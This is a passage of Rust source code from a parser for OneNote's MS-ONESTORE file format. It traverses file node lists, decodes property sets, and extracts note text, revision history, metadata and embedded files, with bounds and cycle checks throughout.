                    if let Some(child_fcr) = node.fcr {
                        if !child_fcr.is_nil_or_zero() {
                            self.traverse_file_data_store_list(child_fcr, depth + 1)?;
                        }
                    }
                }
                FND_FILE_DATA_STORE_OBJECT_REF => {
                    if let Some(obj_fcr) = node.fcr {
                        if !obj_fcr.is_nil_or_zero() && node.payload.len() >= 16 {
                            let guid = read_guid(&node.payload, 0)?;
                            self.file_data_refs.push(FileDataStoreRef { guid, fcr: obj_fcr });
                        }
                    }
                }
                FND_GLOBAL_ID_TABLE_START
                | FND_GLOBAL_ID_TABLE_START2
                | FND_GLOBAL_ID_TABLE_END
                | FND_ROOT_OBJECT_REFERENCE2
                | FND_ROOT_OBJECT_REFERENCE3 => {}
                _ => {}
            }
        }

        if let Some(rev) = current_rev.take() {
            os.revisions.push(rev);
        }
        Ok(())
    }

    fn traverse_object_group_list(
        &mut self,
        fcr: FileChunkReference,
        rev: &mut RevisionRecord,
        depth: usize,
    ) -> Result<(), OneStoreError> {
        let nodes = self.read_file_node_list(fcr, depth)?;
        for node in nodes {
            check_cancel(self.cancelled)?;
            match node.id {
                FND_OBJECT_DECLARATION2_REF_COUNT
                | FND_OBJECT_DECLARATION2_LARGE_REF_COUNT
                | FND_READ_ONLY_OBJECT_DECLARATION2_REF_COUNT
                | FND_READ_ONLY_OBJECT_DECLARATION2_LARGE_REF_COUNT
                | FND_OBJECT_DECLARATION_WITH_REF_COUNT
                | FND_OBJECT_DECLARATION_WITH_REF_COUNT2 => {
                    if let Some(obj) = self.decode_object_declaration(&node)? {
                        rev.objects.push(obj);
                    }
                }
                FND_OBJECT_DECLARATION_FILE_DATA3_REF_COUNT
                | FND_OBJECT_DECLARATION_FILE_DATA3_LARGE_REF_COUNT => {
                    if let Some(decl) = decode_file_data3_decl(&node)? {
                        rev.file_data_decls.push(decl);
                    }
                }
                FND_OBJECT_GROUP_START | FND_OBJECT_GROUP_END => {}
                _ => {}
            }
        }
        Ok(())
    }

    fn traverse_file_data_store_list(
        &mut self,
        fcr: FileChunkReference,
        depth: usize,
    ) -> Result<(), OneStoreError> {
        let nodes = self.read_file_node_list(fcr, depth)?;
        for node in nodes {
            check_cancel(self.cancelled)?;
            if node.id == FND_FILE_DATA_STORE_OBJECT_REF {
                if let Some(obj_fcr) = node.fcr {
                    if !obj_fcr.is_nil_or_zero() && node.payload.len() >= 16 {
                        let guid = read_guid(&node.payload, 0)?;
                        self.file_data_refs.push(FileDataStoreRef { guid, fcr: obj_fcr });
                    }
                }
            }
        }
        Ok(())
    }

    /// Read a chain of `FileNodeListFragment`s, validating magic/footer and detecting cycles.
    fn read_file_node_list(
        &mut self,
        start_fcr: FileChunkReference,
        depth: usize,
    ) -> Result<Vec<RawFileNode>, OneStoreError> {
        if depth > MAX_TRAVERSAL_DEPTH {
            return Err(OneStoreError::BoundsExceeded);
        }
        let mut nodes = Vec::new();
        let mut visited_offsets = HashSet::new();
        let mut current = start_fcr;
        let mut list_frags = 0usize;

        while !current.is_nil_or_zero() {
            check_cancel(self.cancelled)?;
            if !visited_offsets.insert(current.stp) {
                return Err(OneStoreError::CycleDetected);
            }
            list_frags += 1;
            self.total_fragments += 1;
            if list_frags > MAX_FRAGMENTS_PER_LIST || self.total_fragments > MAX_TOTAL_FRAGMENTS {
                return Err(OneStoreError::BoundsExceeded);
            }

            let frag = current.slice(self.data)?;
            if frag.len() < 36 {
                return Err(OneStoreError::Truncated);
            }

            let magic = read_u64(frag, 0)?;
            if magic != FILE_NODE_LIST_HEADER_MAGIC {
                return Err(OneStoreError::InvalidFragmentMagic);
            }

            let footer_offset = frag.len() - 8;
            let footer = read_u64(frag, footer_offset)?;
            if footer != FILE_NODE_LIST_FOOTER_MAGIC {
                return Err(OneStoreError::InvalidFooterMagic);
            }

            let next_fcr = read_fcr64x32(frag, frag.len() - 20)?;
            let nodes_region = &frag[16..frag.len() - 20];
            let mut pos = 0usize;

            while pos + 4 <= nodes_region.len() {
                check_cancel(self.cancelled)?;
                let hdr = read_u32(nodes_region, pos)?;
                if hdr == 0 {
                    break;
                }
                let id = (hdr & 0x03FF) as u16;
                if id == FND_CHUNK_TERMINATOR {
                    break;
                }
                let size = ((hdr >> 10) & 0x1FFF) as usize;
                let stp_fmt = ((hdr >> 23) & 0x03) as u8;
                let cb_fmt = ((hdr >> 25) & 0x03) as u8;
                let base_type = ((hdr >> 27) & 0x0F) as u8;

                if size < 4 || pos + size > nodes_region.len() {
                    return Err(OneStoreError::MalformedNode);
                }

                self.total_nodes += 1;
                if self.total_nodes > MAX_TOTAL_NODES {
                    return Err(OneStoreError::BoundsExceeded);
                }

                let body = &nodes_region[pos + 4..pos + size];
                let (fcr, rest) = if base_type == 1 || base_type == 2 {
                    let (parsed_fcr, consumed) = decode_fnd_chunk_ref(body, stp_fmt, cb_fmt)?;
                    (Some(parsed_fcr), body[consumed..].to_vec())
                } else {
                    (None, body.to_vec())
                };

                nodes.push(RawFileNode {
                    id,
                    fcr,
                    payload: rest,
                });

                pos += size;
            }

            current = next_fcr;
        }

        Ok(nodes)
    }

    fn decode_object_declaration(
        &mut self,
        node: &RawFileNode,
    ) -> Result<Option<ParsedObject>, OneStoreError> {
        let Some(blob_fcr) = node.fcr else {
            return Ok(None);
        };
        if blob_fcr.is_nil_or_zero() {
            return Ok(None);
        }
        if node.payload.len() < 8 {
            return Err(OneStoreError::MalformedNode);
        }
        let oid = CompactId::from_u32(read_u32(&node.payload, 0)?);
        let jcid = read_u32(&node.payload, 4)?;
        // Only parse property-set objects (`IsPropertySet` bit 0x0002_0000).
        if (jcid & 0x0002_0000) == 0 {
            return Ok(None);
        }
        let blob = blob_fcr.slice(self.data)?;
        match parse_object_space_prop_set(blob, oid, jcid, blob_fcr.stp, self.cancelled) {
            Ok(obj) => Ok(Some(obj)),
            Err(OneStoreError::Cancelled) => Err(OneStoreError::Cancelled),
            Err(_) => {
                self.warnings += 1;
                Ok(None)
            }
        }
    }

    fn finalize(
        mut self,
        header: Option<OneStoreHeader>,
    ) -> Result<ParsedOneNote, OneStoreError> {
        if !self.loose_revision.objects.is_empty() || !self.loose_revision.file_data_decls.is_empty()
        {
            let mut os = ObjectSpaceRecord::new(None);
            os.revisions.push(self.loose_revision);
            self.object_spaces.push(os);
        }

        // Build lookup maps for correlating embedded FileDataStoreObjects with filenames/extensions.
        let mut guid_to_meta: HashMap<[u8; 16], EmbeddedMeta> = HashMap::new();
        for os in &self.object_spaces {
            for rev in &os.revisions {
                let mut oid_to_file_meta: HashMap<CompactId, EmbeddedMeta> = HashMap::new();
                for obj in &rev.objects {
                    if obj.jcid == JCID_EMBEDDED_FILE_NODE || obj.jcid == JCID_IMAGE_NODE {
                        if let Some(container_oid) = obj.embedded_container_oid {
                            oid_to_file_meta.insert(
                                container_oid,
                                EmbeddedMeta {
                                    filename: obj.embedded_filename.clone(),
                                    extension: None,
                                    source_filepath: obj.source_filepath.clone(),
                                    timestamp: obj
                                        .modified_at
                                        .clone()
                                        .or_else(|| obj.created_at.clone()),
                                },
                            );
                        }
                    }
                }
                for decl in &rev.file_data_decls {
                    if let Some(guid) = extract_guid_from_ref(&decl.file_data_ref) {
                        let entry = guid_to_meta.entry(guid).or_default();
                        if entry.extension.is_none() {
                            entry.extension = decl.extension.clone();
                        }
                        if let Some(meta) = oid_to_file_meta.get(&decl.oid) {
                            if entry.filename.is_none() {
                                entry.filename = meta.filename.clone();
                            }
                            if entry.source_filepath.is_none() {
                                entry.source_filepath = meta.source_filepath.clone();
                            }
                            if entry.timestamp.is_none() {
                                entry.timestamp = meta.timestamp.clone();
                            }
                        }
                    }
                }
            }
        }

        // Extract notes from all object spaces and revisions.
        let mut notes = Vec::new();
        for os in &self.object_spaces {
            check_cancel(self.cancelled)?;
            let os_guid_str = os.gosid.map(|g| g.format());

            // Collect revision-level roles (applying RevisionRoleDeclaration overrides).
            let mut rev_roles: Vec<Option<u32>> = Vec::with_capacity(os.revisions.len());
            for rev in &os.revisions {
                let role = rev
                    .rid
                    .and_then(|rid| os.role_overrides.get(&rid).copied())
                    .or(rev.role);
                rev_roles.push(role);
            }

            // Build object-space fallback metadata (author/title/timestamps) across revisions.
            let mut os_fallback_title: Option<String> = None;
            let mut os_fallback_author: Option<String> = None;
            let mut os_fallback_created: Option<String> = None;
            let mut author_by_oid: HashMap<CompactId, String> = HashMap::new();
            let mut author_by_ext_guid: HashMap<ExtendedGuid, String> = HashMap::new();

            for rev in &os.revisions {
                for obj in &rev.objects {
                    if let Some(author) = &obj.author_string {
                        author_by_oid.insert(obj.oid, author.clone());
                        if let Some(ext) = obj.oid.resolve(&rev.global_id_table) {
                            author_by_ext_guid.insert(ext, author.clone());
                        }
                        os_fallback_author = Some(author.clone());
                    }
                    if let Some(title) = &obj.cached_title {
                        os_fallback_title = Some(title.clone());
                    }
                    if os_fallback_created.is_none() && obj.created_at.is_some() {
                        os_fallback_created = obj.created_at.clone();
                    }
                }
            }

            // Extract per-revision note payloads first so we can accurately determine
            // which revision is the latest active (non-deleted) content revision.
            struct RevDraft {
                revision_index: u32,
                revision_guid: Option<String>,
                revision_role: Option<u32>,
                title: Option<String>,
                text: String,
                author: Option<String>,
                created_at: Option<String>,
                modified_at: Option<String>,
                text_encodings: Vec<String>,
                byte_offset: u64,
            }

            let mut drafts: Vec<RevDraft> = Vec::new();
            for (idx, rev) in os.revisions.iter().enumerate() {
                check_cancel(self.cancelled)?;
                let role = rev_roles[idx];
                let mut title_child_oids: HashSet<CompactId> = HashSet::new();
                let mut oid_map: HashMap<CompactId, &ParsedObject> = HashMap::new();
                for obj in &rev.objects {
                    oid_map.insert(obj.oid, obj);
                }

                // Identify title nodes and their direct child OE nodes.
                let mut rev_title: Option<String> = None;
                let mut rev_author: Option<String> = None;
                let mut rev_created: Option<String> = rev.time_creation.clone();
                let mut rev_modified: Option<String> = None;
                let mut first_offset: Option<u64> = None;

                for obj in &rev.objects {
                    if first_offset.is_none() {
                        first_offset = Some(obj.byte_offset);
                    }
                    if let Some(cached) = &obj.cached_title {
                        rev_title = Some(cached.clone());
                    }
                    if obj.jcid == JCID_PAGE_NODE {
                        if let Some(title_oid) = obj.title_oid {
                            if let Some(title_obj) = oid_map.get(&title_oid) {
                                collect_title_text(
                                    title_obj,
                                    &oid_map,
                                    &mut title_child_oids,
                                    &mut rev_title,
                                );
                            }
                        }
                    } else if obj.jcid == JCID_TITLE_NODE {
                        collect_title_text(obj, &oid_map, &mut title_child_oids, &mut rev_title);
                    }

                    if let Some(author) = &obj.author_string {
                        rev_author = Some(author.clone());
                    } else if let Some(a_oid) = obj.author_oid {
                        if let Some(author) = oid_map
                            .get(&a_oid)
                            .and_then(|o| o.author_string.clone())
                            .or_else(|| {
                                a_oid
                                    .resolve(&rev.global_id_table)
                                    .and_then(|ext| author_by_ext_guid.get(&ext).cloned())
                            })
                            .or_else(|| author_by_oid.get(&a_oid).cloned())
                        {
                            rev_author = Some(author);
                        }
                    }

                    if obj.created_at.is_some() {
                        if rev_created.is_none()
                            || obj.jcid == JCID_PAGE_NODE
                            || obj.jcid == JCID_PAGE_METADATA
                            || obj.jcid == JCID_REVISION_METADATA
                        {
                            rev_created = obj.created_at.clone();
                        }
                    }
                    if obj.modified_at.is_some() {
                        rev_modified = obj.modified_at.clone();
                    }
                }

                let mut body_runs: Vec<String> = Vec::new();
                let mut saw_utf16 = false;
                let mut saw_ascii = false;

                for obj in &rev.objects {
                    if title_child_oids.contains(&obj.oid) || obj.jcid == JCID_TITLE_NODE {
                        if !obj.text_utf16.is_empty() {
                            saw_utf16 = true;
                        }
                        if !obj.text_ascii.is_empty() {
                            saw_ascii = true;
                        }
                        continue;
                    }
                    for run in &obj.text_utf16 {
                        if !run.is_empty() {
                            saw_utf16 = true;
                            body_runs.push(run.clone());
                        }
                    }
                    for run in &obj.text_ascii {
                        if !run.is_empty() {
                            saw_ascii = true;
                            body_runs.push(run.clone());
                        }
                    }
                }

                // Skip pure-metadata/container revisions with neither body text nor title.
                if body_runs.is_empty() && rev_title.is_none() {
                    continue;
                }

                let text = body_runs.join("\n");
                let mut encodings = Vec::new();
                if saw_utf16 {
                    encodings.push("utf-16le".to_owned());
                }
                if saw_ascii {
                    encodings.push("ascii".to_owned());
                }

                drafts.push(RevDraft {
                    revision_index: rev.revision_index,
                    revision_guid: rev.rid.map(|r| r.format()),
                    revision_role: role,
                    title: rev_title.or_else(|| os_fallback_title.clone()),
                    text,
                    author: rev_author.or_else(|| os_fallback_author.clone()),
                    created_at: rev_created.or_else(|| os_fallback_created.clone()),
                    modified_at: rev_modified,
                    text_encodings: encodings,
                    byte_offset: first_offset.unwrap_or(0),
                });
            }

            // The latest non-deleted (role != 4) draft is active; all older or deleted drafts are historical.
            let last_active_rev_index = drafts
                .iter()
                .rev()
                .find(|d| d.revision_role != Some(4))
                .map(|d| d.revision_index);

            for draft in drafts {
                let is_deleted = draft.revision_role == Some(4);
                let is_historical_revision =
                    is_deleted || Some(draft.revision_index) != last_active_rev_index;
                notes.push(ExtractedNote {
                    title: draft.title,
                    text: draft.text,
                    author: draft.author,
                    created_at: draft.created_at,
                    modified_at: draft.modified_at,
                    is_historical_revision,
                    revision_index: draft.revision_index,
                    section_guid: self.section_guid.clone(),
                    file_type: self.file_type,
                    object_space_guid: os_guid_str.clone(),
                    revision_guid: draft.revision_guid,
                    revision_role: draft.revision_role,
                    text_encodings: draft.text_encodings,
                    byte_offset: draft.byte_offset,
                });
            }
        }

        // Extract embedded FileDataStoreObjects referenced in FileDataStoreList.
        let mut embedded = Vec::new();
        let mut parsed_embedded_offsets = HashSet::new();
        for fds_ref in &self.file_data_refs {
            check_cancel(self.cancelled)?;
            if embedded.len() >= MAX_EMBEDDED_OBJECTS {
                return Err(OneStoreError::BoundsExceeded);
            }
            let offset = usize::try_from(fds_ref.fcr.stp).map_err(|_| OneStoreError::Truncated)?;
            if !parsed_embedded_offsets.insert(offset) {
                continue;
            }
            let slice = fds_ref.fcr.slice(self.data)?;
            let meta = guid_to_meta.get(&fds_ref.guid);
            let item = parse_file_data_store_object(
                slice,
                fds_ref.fcr.stp,
                Some(format_guid(&fds_ref.guid)),
                self.section_guid.clone(),
                meta.and_then(|m| m.filename.clone()),
                meta.and_then(|m| m.extension.clone()),
                meta.and_then(|m| m.source_filepath.clone()),
            )
            .map(|mut e| {
                e.timestamp = meta.and_then(|m| m.timestamp.clone());
                e
            })?;
            embedded.push(item);
        }

        // Also scan for any unreferenced/orphaned FileDataStoreObject containers.
        let mut scan_pos = 0usize;
        while scan_pos + 52 <= self.data.len() {
            check_cancel(self.cancelled)?;
            let Some(rel) = find_subslice(&self.data[scan_pos..], &GUID_FILE_DATA_STORE_HEADER)
            else {
                break;
            };
            let abs = scan_pos + rel;
            if parsed_embedded_offsets.contains(&abs) {
                scan_pos = abs + 16;
                continue;
            }
            if let Ok(item) = parse_file_data_store_object(
                &self.data[abs..],
                abs as u64,
                None,
                self.section_guid.clone(),
                None,
                None,
                None,
            ) {
                if embedded.len() >= MAX_EMBEDDED_OBJECTS {
                    return Err(OneStoreError::BoundsExceeded);
                }
                parsed_embedded_offsets.insert(abs);
                let advance = 36usize
                    .saturating_add(usize::try_from(item.size).unwrap_or(0))
                    .saturating_add(16);
                embedded.push(item);
                scan_pos = abs.saturating_add(advance).min(self.data.len());
            } else {
                scan_pos = abs + 16;
            }
        }

        Ok(ParsedOneNote {
            header,
            file_type: self.file_type,
            notes,
            embedded,
            warnings: self.warnings,
        })
    }
}

#[derive(Default)]
struct EmbeddedMeta {
    filename: Option<String>,
    extension: Option<String>,
    source_filepath: Option<String>,
    timestamp: Option<String>,
}

struct RawFileNode {
    id: u16,
    fcr: Option<FileChunkReference>,
    payload: Vec<u8>,
}

fn collect_title_text(
    title_obj: &ParsedObject,
    oid_map: &HashMap<CompactId, &ParsedObject>,
    title_child_oids: &mut HashSet<CompactId>,
    rev_title: &mut Option<String>,
) {
    let mut parts = Vec::new();
    for s in &title_obj.text_utf16 {
        if !s.is_empty() {
            parts.push(s.clone());
        }
    }
    for s in &title_obj.text_ascii {
        if !s.is_empty() {
            parts.push(s.clone());
        }
    }
    for child_oid in &title_obj.element_children {
        title_child_oids.insert(*child_oid);
        if let Some(child) = oid_map.get(child_oid) {
            for s in &child.text_utf16 {
                if !s.is_empty() {
                    parts.push(s.clone());
                }
            }
            for s in &child.text_ascii {
                if !s.is_empty() {
                    parts.push(s.clone());
                }
            }
        }
    }
    if !parts.is_empty() && rev_title.is_none() {
        *rev_title = Some(parts.join(" "));
    }
}

fn decode_fnd_chunk_ref(
    data: &[u8],
    stp_fmt: u8,
    cb_fmt: u8,
) -> Result<(FileChunkReference, usize), OneStoreError> {
    let mut pos = 0usize;
    let stp = match stp_fmt {
        0 => {
            let v = read_u64(data, pos)?;
            pos += 8;
            v
        }
        1 => {
            let v = read_u32(data, pos)?;
            pos += 4;
            if v == u32::MAX {
                u64::MAX
            } else {
                u64::from(v)
            }
        }
        2 => {
            let v = read_u16(data, pos)?;
            pos += 2;
            if v == u16::MAX {
                u64::MAX
            } else {
                u64::from(v) * 8
            }
        }
        3 => {
            let v = read_u32(data, pos)?;
            pos += 4;
            if v == u32::MAX {
                u64::MAX
            } else {
                u64::from(v) * 8
            }
        }
        _ => return Err(OneStoreError::MalformedNode),
    };

    let cb = match cb_fmt {
        0 => {
            let v = read_u32(data, pos)?;
            pos += 4;
            u64::from(v)
        }
        1 => {
            let v = read_u64(data, pos)?;
            pos += 8;
            v
        }
        2 => {
            let v = *data.get(pos).ok_or(OneStoreError::MalformedNode)?;
            pos += 1;
            u64::from(v) * 8
        }
        3 => {
            let v = read_u16(data, pos)?;
            pos += 2;
            u64::from(v) * 8
        }
        _ => return Err(OneStoreError::MalformedNode),
    };

    Ok((FileChunkReference { stp, cb }, pos))
}

fn decode_file_data3_decl(node: &RawFileNode) -> Result<Option<FileData3Decl>, OneStoreError> {
    let c_ref_len = if node.id == FND_OBJECT_DECLARATION_FILE_DATA3_LARGE_REF_COUNT {
        4usize
    } else {
        1usize
    };
    let min_header = 8 + c_ref_len;
    if node.payload.len() < min_header {
        return Err(OneStoreError::MalformedNode);
    }
    let oid = CompactId::from_u32(read_u32(&node.payload, 0)?);
    let mut pos = min_header;
    let (file_data_ref, next_pos) = read_string_in_storage_buffer(&node.payload, pos)?;
    pos = next_pos;
    let extension = if pos + 4 <= node.payload.len() {
        let (ext, _) = read_string_in_storage_buffer(&node.payload, pos)?;
        let trimmed = ext.trim().to_owned();
        if trimmed.is_empty() {
            None
        } else {
            Some(trimmed)
        }
    } else {
        None
    };

    Ok(Some(FileData3Decl {
        oid,
        file_data_ref,
        extension,
    }))
}

fn read_string_in_storage_buffer(data: &[u8], offset: usize) -> Result<(String, usize), OneStoreError> {
    let cch = read_u32(data, offset)? as usize;
    let byte_len = cch.checked_mul(2).ok_or(OneStoreError::MalformedNode)?;
    if byte_len > MAX_TEXT_BYTES_PER_RUN {
        return Err(OneStoreError::BoundsExceeded);
    }
    let start = offset + 4;
    let end = start.checked_add(byte_len).ok_or(OneStoreError::MalformedNode)?;
    let bytes = data.get(start..end).ok_or(OneStoreError::MalformedNode)?;
    Ok((decode_utf16le(bytes), end))
}

/// Parse an `ObjectSpaceObjectPropSet` (`[MS-ONESTORE]` Section 2.6.1).
fn parse_object_space_prop_set(
    blob: &[u8],
    oid: CompactId,
    jcid: u32,
    byte_offset: u64,
    cancelled: &AtomicBool,
) -> Result<ParsedObject, OneStoreError> {
    check_cancel(cancelled)?;
    let mut pos = 0usize;

    // 1. OIDs stream (always present).
    let (oids_hdr, oids) = read_compact_id_stream(blob, &mut pos)?;
    let osid_not_present = (oids_hdr & 0x8000_0000) != 0;
    let mut ext_present = (oids_hdr & 0x4000_0000) != 0;

    // 2. OSIDs stream (present unless OsidStreamNotPresent bit is set).
    let osids = if !osid_not_present {
        let (osids_hdr, list) = read_compact_id_stream(blob, &mut pos)?;
        ext_present = (osids_hdr & 0x4000_0000) != 0;
        list
    } else {
        Vec::new()
    };

    // 3. ContextIDs stream (present if ExtendedStreamsPresent bit is set).
    let context_ids = if ext_present {
        let (_ctx_hdr, list) = read_compact_id_stream(blob, &mut pos)?;
        list
    } else {
        Vec::new()
    };

    let mut obj = ParsedObject {
        oid,
        jcid,
        byte_offset,
        text_utf16: Vec::new(),
        text_ascii: Vec::new(),
        cached_title: None,
        title_oid: None,
        author_string: None,
        author_oid: None,
        created_at: None,
        modified_at: None,
        element_children: Vec::new(),
        embedded_filename: None,
        source_filepath: None,
        embedded_container_oid: None,
    };

    let mut streams = IdStreamCursors {
        oids: &oids,
        oid_pos: 0,
        osids: &osids,
        osid_pos: 0,
        context_ids: &context_ids,
        ctx_pos: 0,
    };

    if pos < blob.len() {
        parse_property_set(blob, &mut pos, &mut streams, &mut obj, 0, cancelled)?;
    }

    Ok(obj)
}

fn read_compact_id_stream(
    blob: &[u8],
    pos: &mut usize,
) -> Result<(u32, Vec<CompactId>), OneStoreError> {
    let hdr = read_u32(blob, *pos)?;
    *pos += 4;
    let count = (hdr & 0x00FF_FFFF) as usize;
    if count > MAX_OID_STREAM_COUNT {
        return Err(OneStoreError::BoundsExceeded);
    }
    let byte_len = count.checked_mul(4).ok_or(OneStoreError::BoundsExceeded)?;
    let end = pos
        .checked_add(byte_len)
        .ok_or(OneStoreError::BoundsExceeded)?;
    if end > blob.len() {
        return Err(OneStoreError::MalformedNode);
    }
    let mut ids = Vec::with_capacity(count);
    for idx in 0..count {
        let raw = read_u32(blob, *pos + idx * 4)?;
        ids.push(CompactId::from_u32(raw));
    }
    *pos = end;
    Ok((hdr, ids))
}

struct IdStreamCursors<'a> {
    oids: &'a [CompactId],
    oid_pos: usize,
    osids: &'a [CompactId],
    osid_pos: usize,
    context_ids: &'a [CompactId],
    ctx_pos: usize,
}

impl IdStreamCursors<'_> {
    fn next_oid(&mut self) -> Option<CompactId> {
        let v = self.oids.get(self.oid_pos).copied();
        if v.is_some() {
            self.oid_pos += 1;
        }
        v
    }

    fn take_oids(&mut self, count: usize) -> Vec<CompactId> {
        let avail = self.oids.len().saturating_sub(self.oid_pos);
        let take = count.min(avail);
        let slice = &self.oids[self.oid_pos..self.oid_pos + take];
        self.oid_pos += take;
        slice.to_vec()
    }

    fn skip_osids(&mut self, count: usize) {
        self.osid_pos = self.osid_pos.saturating_add(count).min(self.osids.len());
    }

    fn skip_ctxs(&mut self, count: usize) {
        self.ctx_pos = self
            .ctx_pos
            .saturating_add(count)
            .min(self.context_ids.len());
    }
}

fn parse_property_set(
    blob: &[u8],
    pos: &mut usize,
    streams: &mut IdStreamCursors<'_>,
    obj: &mut ParsedObject,
    depth: usize,
    cancelled: &AtomicBool,
) -> Result<(), OneStoreError> {
    check_cancel(cancelled)?;
    if depth > MAX_PROPERTY_DEPTH {
        return Err(OneStoreError::BoundsExceeded);
    }
    let c_props = read_u16(blob, *pos)? as usize;
    *pos += 2;
    if c_props > MAX_PROPERTIES_PER_SET {
        return Err(OneStoreError::BoundsExceeded);
    }
    let prids_bytes = c_props.checked_mul(4).ok_or(OneStoreError::BoundsExceeded)?;
    if *pos + prids_bytes > blob.len() {
        return Err(OneStoreError::MalformedNode);
    }
    let mut prids = Vec::with_capacity(c_props);
    for i in 0..c_props {
        prids.push(read_u32(blob, *pos + i * 4)?);
    }
    *pos += prids_bytes;

    for prid in prids {
        check_cancel(cancelled)?;
        let prt = ((prid >> 26) & 0x1F) as u8;
        parse_property_value(blob, pos, prid, prt, streams, obj, depth, cancelled)?;
    }

    Ok(())
}

#[allow(clippy::too_many_arguments)]
fn parse_property_value(
    blob: &[u8],
    pos: &mut usize,
    prid: u32,
    prt: u8,
    streams: &mut IdStreamCursors<'_>,
    obj: &mut ParsedObject,
    depth: usize,
    cancelled: &AtomicBool,
) -> Result<(), OneStoreError> {
    match prt {
        0x01 | 0x02 => {
            // NoData or Bool (bit 31 of PropertyID).
        }
        0x03 => {
            if *pos + 1 > blob.len() {
                return Err(OneStoreError::MalformedNode);
            }
            *pos += 1;
        }
        0x04 => {
            if *pos + 2 > blob.len() {
                return Err(OneStoreError::MalformedNode);
            }
            *pos += 2;
        }
        0x05 => {
            let val = read_u32(blob, *pos)?;
            *pos += 4;
            match prid {
                PRID_CREATION_TIME_STAMP_TIME32 => {
                    if let Some(ts) = time32_to_rfc3339(val) {
                        obj.created_at = Some(ts);
                    }
                }
                PRID_LAST_MODIFIED_TIME_TIME32 => {
                    if let Some(ts) = time32_to_rfc3339(val) {
                        obj.modified_at = Some(ts);
                    }
                }
                _ => {}
            }
        }
        0x06 => {
            let val = read_u64(blob, *pos)?;
            *pos += 8;
            match prid {
                PRID_TOPOLOGY_CREATION_TIME_STAMP | PRID_CREATION_TIME_STAMP_FILETIME => {
                    if let Some(ts) = filetime_to_rfc3339(val) {
                        obj.created_at = Some(ts);
                    }
                }
                PRID_LAST_MODIFIED_TIME_STAMP => {
                    if let Some(ts) = filetime_to_rfc3339(val) {
                        obj.modified_at = Some(ts);
                    }
                }
                _ => {}
            }
        }
        0x07 => {
            let cb = read_u32(blob, *pos)? as usize;
            *pos += 4;
            if cb > MAX_TEXT_BYTES_PER_RUN {
                return Err(OneStoreError::BoundsExceeded);
            }
            let end = pos.checked_add(cb).ok_or(OneStoreError::MalformedNode)?;
            let slice = blob.get(*pos..end).ok_or(OneStoreError::MalformedNode)?;
            *pos = end;

            match prid {
                PRID_RICH_EDIT_TEXT_UNICODE => {
                    let s = decode_utf16le(slice);
                    if !s.is_empty() {
                        obj.text_utf16.push(s);
                    }
                }
                PRID_RICH_EDIT_TEXT_ASCII => {
                    let s = decode_ascii_or_utf8(slice);
                    if !s.is_empty() {
                        obj.text_ascii.push(s);
                    }
                }
                PRID_CACHED_TITLE_STRING | PRID_CACHED_TITLE_STRING_FROM_GEN => {
                    let s = decode_utf16le(slice);
                    if !s.is_empty() {
                        obj.cached_title = Some(s);
                    }
                }
                PRID_AUTHOR_STRING
                | PRID_AUTHOR_MOST_RECENT_STRING
                | PRID_AUTHOR_ORIGINAL_STRING => {
                    let s = decode_utf16le(slice);
                    if !s.is_empty() {
                        obj.author_string = Some(s);
                    }
                }
                PRID_EMBEDDED_FILE_NAME | PRID_IMAGE_FILENAME => {
                    let s = decode_utf16le(slice);
                    if !s.is_empty() {
                        obj.embedded_filename = Some(s);
                    }
                }
                PRID_SOURCE_FILEPATH => {
                    let s = decode_utf16le(slice);
                    if !s.is_empty() {
                        obj.source_filepath = Some(s);
                    }
                }
                _ => {}
            }
        }
        0x08 => {
            // ObjectID: consumes 1 CompactID from OIDs stream.
            if let Some(id) = streams.next_oid() {
                match prid {
                    PRID_TITLE_OID => obj.title_oid = Some(id),
                    PRID_AUTHOR_OID | PRID_AUTHOR_MOST_RECENT_OID => obj.author_oid = Some(id),
                    PRID_EMBEDDED_FILE_CONTAINER | PRID_PICTURE_CONTAINER => {
                        obj.embedded_container_oid = Some(id);
                    }
                    _ => {}
                }
            }
        }
        0x09 => {
            // ArrayOfObjectIDs: u32 count in rgData, consumes `count` OIDs from OIDs stream.
            let count = read_u32(blob, *pos)? as usize;
            *pos += 4;
            if count > MAX_OID_STREAM_COUNT {
                return Err(OneStoreError::BoundsExceeded);
            }
            let ids = streams.take_oids(count);
            if prid == PRID_ELEMENT_CHILD_NODES || prid == PRID_CONTENT_CHILD_NODES {
                obj.element_children.extend(ids);
            }
        }
        0x0A => {
            streams.skip_osids(1);
        }
        0x0B => {
            let count = read_u32(blob, *pos)? as usize;
            *pos += 4;
            if count > MAX_OID_STREAM_COUNT {
                return Err(OneStoreError::BoundsExceeded);
            }
            streams.skip_osids(count);
        }
        0x0C => {
            streams.skip_ctxs(1);
        }
        0x0D => {
            let count = read_u32(blob, *pos)? as usize;
            *pos += 4;
            if count > MAX_OID_STREAM_COUNT {
                return Err(OneStoreError::BoundsExceeded);
            }
            streams.skip_ctxs(count);
        }
        0x10 => {
            // ArrayOfPropertyValues: count (u32), elem_prid (u32), then `count` values.
            let count = read_u32(blob, *pos)? as usize;
            *pos += 4;
            if count > MAX_PROPERTIES_PER_SET {
                return Err(OneStoreError::BoundsExceeded);
            }
            if count > 0 {
                let elem_prid = read_u32(blob, *pos)?;
                *pos += 4;
                let elem_prt = ((elem_prid >> 26) & 0x1F) as u8;
                for _ in 0..count {
                    parse_property_value(
                        blob,
                        pos,
                        elem_prid,
                        elem_prt,
                        streams,
                        obj,
                        depth + 1,
                        cancelled,
                    )?;
                }
            }
        }
        0x11 => {
            // Nested PropertySet.
            parse_property_set(blob, pos, streams, obj, depth + 1, cancelled)?;
        }
        _ => return Err(OneStoreError::MalformedNode),
    }
    Ok(())
}

/// Parse a `FileDataStoreObject` (`[MS-ONESTORE]` Section 2.5.19).
pub fn parse_file_data_store_object(
    slice: &[u8],
    base_offset: u64,
    file_data_guid: Option<String>,
    section_guid: Option<String>,
    filename: Option<String>,
    extension: Option<String>,
    source_filepath: Option<String>,
) -> Result<ExtractedEmbedded, OneStoreError> {
    // Header: 16B guidHeader + 8B cbLength + 4B unused + 8B reserved = 36 bytes, + 16B footer = 52 min.
    if slice.len() < 52 {
        return Err(OneStoreError::InvalidFileDataStoreObject);
    }
    if slice[0..16] != GUID_FILE_DATA_STORE_HEADER {
        return Err(OneStoreError::InvalidFileDataStoreObject);
    }
    let cb_length = read_u64(slice, 16)?;
    let payload_len =
        usize::try_from(cb_length).map_err(|_| OneStoreError::InvalidFileDataStoreObject)?;
    let payload_end = 36usize
        .checked_add(payload_len)
        .ok_or(OneStoreError::InvalidFileDataStoreObject)?;
    if payload_end + 16 > slice.len() {
        return Err(OneStoreError::InvalidFileDataStoreObject);
    }

